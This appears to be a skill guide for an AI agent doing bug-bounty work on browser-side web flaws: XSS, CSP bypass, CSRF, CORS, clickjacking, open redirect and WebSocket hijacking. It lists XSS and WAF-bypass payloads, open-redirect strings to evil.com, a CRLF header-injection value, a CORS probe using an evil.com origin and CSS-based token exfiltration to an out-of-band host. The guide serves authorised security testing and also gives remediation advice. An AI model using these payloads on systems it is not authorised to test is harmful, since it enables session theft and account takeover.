---
name: web-client-side
description: >-
  Hunt bugs at the browser trust boundary: XSS (reflected, stored, DOM), HTML
  injection, CSP bypass, DOM clobbering and postMessage, CSRF, CORS
  misconfiguration, clickjacking, open redirect and WebSocket hijacking. Use when a
  target reflects input into HTML/JS, handles postMessage, emits Access-Control-*
  headers, can be framed, redirects via a parameter, or uses WebSockets. Server-side
  injection is in `web-injection` and `web-server-side`.
---

# Web Client-Side (browser-trust boundary)

These bugs exploit what the browser trusts: same-origin reads, cookie
auto-attachment, framing, redirects, and cross-window messaging. Run
`methodology` first. The recurring FP trap here is **proving execution/impact in a
real browser**, not just reflecting a marker.

---

## XSS

**Context determines the payload** — find where input lands, break out of that context:
```
HTML body:     <img src=x onerror=alert(document.domain)>   <svg/onload=alert(1)>
attribute:     "><svg onload=alert(1)>   " onmouseover=alert(1) x="
JS string:     ';alert(1)//   </script><svg onload=alert(1)>
URL context:   javascript:alert(1)
WAF bypass:    <svg/onload=...> → <img/src/onerror=...> → unicode/HTML-entity →
               double-encode → \x3c → no-space tag <svg/onload=alert(1)//
```
**Stored XSS:** place payload in a persisted field (name, comment, config, filename,
SVG upload → `web-server-side`), then confirm it renders *elsewhere* (admin panel,
other users). Headless agents often can't confirm render — flag for a real-browser
check.

**DOM XSS** — map source → sink in JS bundles (no server round-trip):
```
sources: location.hash/search, document.referrer, postMessage data, localStorage, name
sinks:   innerHTML, outerHTML, document.write, eval, setTimeout(str), Function(),
         jQuery .html(), insertAdjacentHTML, Range.createContextualFragment,
         React dangerouslySetInnerHTML, Angular/Vue template binding
```
Hash-based (`#`) payloads never reach the server → bypass server filtering entirely.
Use PortSwigger DOM-Invader / Dalfox AST mode to find source→sink, then confirm in
a browser.

**Proof / severity:** `alert(document.domain)` proves execution; the *reportable*
impact is session/cookie theft, a state-changing action as the victim, or stored
XSS firing for other users. Self-XSS alone is not a finding (chain with CSRF).
Reflected = Medium–High, stored/admin-context = High, UI is a CVSS judgment call
(see `reporting`).

### Bypassing CSP

A found injection point that CSP blocks is not automatically dead — but a CSP
bypass is **not itself XSS**. You still need to land actual script execution (or a
data-exfil sink) in a real browser; "CSP is weak" alone is not a finding. Read the
policy (`Content-Security-Policy` header / meta) and look for:
```
unsafe-inline          inline <script>/handlers run → inject directly
unsafe-eval            eval/Function/setTimeout(str) sinks become usable
missing object-src     <object>/<embed> data: or Flash-style vectors
missing base-uri       inject <base href=//evil> to redirect relative script src
nonce reused/static    a predictable or page-reused nonce → add it to your <script>
                       (a per-request random nonce defeats this)
allowlisted CDN with a JSONP/Angular/known gadget   e.g. a trusted host serving a
   callback endpoint (?callback=) or an AngularJS/other library on the allowlist →
   use the gadget to execute (CSP-bypass gadget hunting, à la Google CSP Evaluator)
'strict-dynamic' + an injectable existing script loader
report-only policy (Content-Security-Policy-Report-Only)   — not enforced at all
```
Also: `base-uri` + relative `<script src="app.js">` → `<base>` hijack; dangling-markup
for data exfil when script is fully blocked. Confirm execution in a browser; if you
can only show the policy is permissive but not *execute*, report it as a hardening
issue (Low), not XSS.

## HTML injection

Input rendered as raw HTML but **not** executing JS (sanitizer strips scripts but
allows tags). Enables phishing (injected login form), UI redress, dangling-markup
data capture. Lower severity than XSS; escalate here once script execution is
possible → it becomes XSS.

## Advanced client-side

```
DOM clobbering  — inject id/name HTML to overwrite JS globals (e.g. config.url);
                  bypasses some DOMPurify configs (Bentkowski research)
postMessage     — handler with missing/loose origin check → inject into a sink, or
                  leak data to an attacker window; also OAuth web_message token theft
service worker  — if you can register one same-origin, intercept requests
CSS injection   — attribute selectors exfiltrate token chars one-by-one via OOB
                  (background-image: url(OOB/leak)); works where script is blocked
prototype poll. — client-side __proto__ pollution reaching a DOM sink → DOM XSS
```

## CSRF

```
curl/HTML form that performs a state-changing action using the victim's cookies.
Test: does the action succeed with no/invalid CSRF token? With the token removed?
SameSite bypasses:  Lax lets top-level GET/navigation through → GraphQL mutation via
  GET, or a state-change on GET; sibling-subdomain (Lax is per-site, not per-origin);
  default-Lax 2-min window on fresh cookies; method override (POST→GET).
Content-type:  JSON CSRF via text/plain or missing CORS preflight; Flash/form text/plain.
```
Reportable CSRF needs a **sensitive** action (email/password change, fund transfer,
account delete, account linking). Logout CSRF and non-sensitive actions are
rejected. Chains to ATO (email change → reset) → `web-auth-access-control`.

## CORS misconfiguration

```
curl -s -i -H "Origin: https://evil.com" https://HOST/api/x
# finding = reflected: Access-Control-Allow-Origin: https://evil.com  +  ...-Credentials: true
# plus the response returns sensitive authenticated data to that origin
```
Bypass shapes: origin reflection, `null` origin (sandboxed iframe / `data:`),
unanchored subdomain regex (`^https://.*\.target\.com` matches `target.com.evil.com`),
prefix/suffix match, pre-flight gating gaps. **High only with a credentialed
cross-origin read of sensitive data, proven in a browser.** `ACAO: *` without
credentials, or without sensitive data, is Low/info — say so.

## Clickjacking

Missing `X-Frame-Options` / CSP `frame-ancestors` + a sensitive state-changing
page. Header absence alone is **not** a finding — frame it in a real browser and
prove a sensitive action survives the cross-site context (SameSite cookies /
framebusting JS can defeat it). Targets: money transfer, account settings, OAuth
consent, login.

## Open redirect

```
/redirect?url=//evil.com   ?url=https://evil.com   ?url=https://trusted@evil.com
?url=/\/\evil.com   ?next=javascript:alert(1)   //evil.com%2f..%2f   #@evil.com
```
Low alone (rejected on most programs). It pays as a chain link: OAuth
`redirect_uri` token theft → ATO (→ `web-auth-access-control`), or open redirect on
an allowlisted domain to defeat exact-match validation.
Test every redirect parameter for CRLF too (`%0d%0aX-Test:1`): a new header in the
response is worth far more than the redirect (→ `web-server-side`).

## WebSocket (CSWSH & more)

```
Cross-Site WebSocket Hijacking: WS handshake relies on cookies with no CSRF token
  and no Origin validation → attacker page opens a ws:// to the target with the
  victim's cookies, reads/sends messages.
Also: no per-message authz (subscribe to another user's stream by id),
  socket.io/SignalR namespace-room authz bypass, Upgrade smuggling.
```
Test: replay the handshake from an off-origin page; check Origin enforcement and
whether messages carry independent auth. Targets: chat, live dashboards, trading,
notifications.

---

## Validation gates

| Class | Proof |
|---|---|
| XSS | execution in a real browser + a reportable impact (session/action/other-user) |
| CSRF | sensitive action completes cross-site with victim cookies |
| CORS | credentialed cross-origin read of sensitive data, in a browser |
| clickjacking | sensitive action performed through an invisible frame, in a browser |
| open redirect | lands on attacker host AND a chain (OAuth/token) — else Low |
| CSWSH | off-origin page reads/sends authenticated WS messages |

## Remediation (concise)

Context-aware output encoding + CSP; sanitize with a vetted library (and configure
it against clobbering); exact-origin CORS allow-list, never reflect with
credentials; `X-Frame-Options: DENY` / `frame-ancestors 'none'`; allow-list
redirect targets; validate the WS `Origin` and add a CSRF token to the handshake +
per-message authz; `SameSite=Lax/Strict` + anti-CSRF tokens on state changes.

## Handoffs

- Server-side injection (SQLi/SSTI/XXE), SSRF, upload-as-RCE → `web-injection` /
  `web-server-side`.
- The ATO that CSRF / open-redirect / postMessage chains reach → `web-auth-access-control`.
- Verify-or-kill, browser-proof discipline → `methodology`. Write-up → `reporting`.
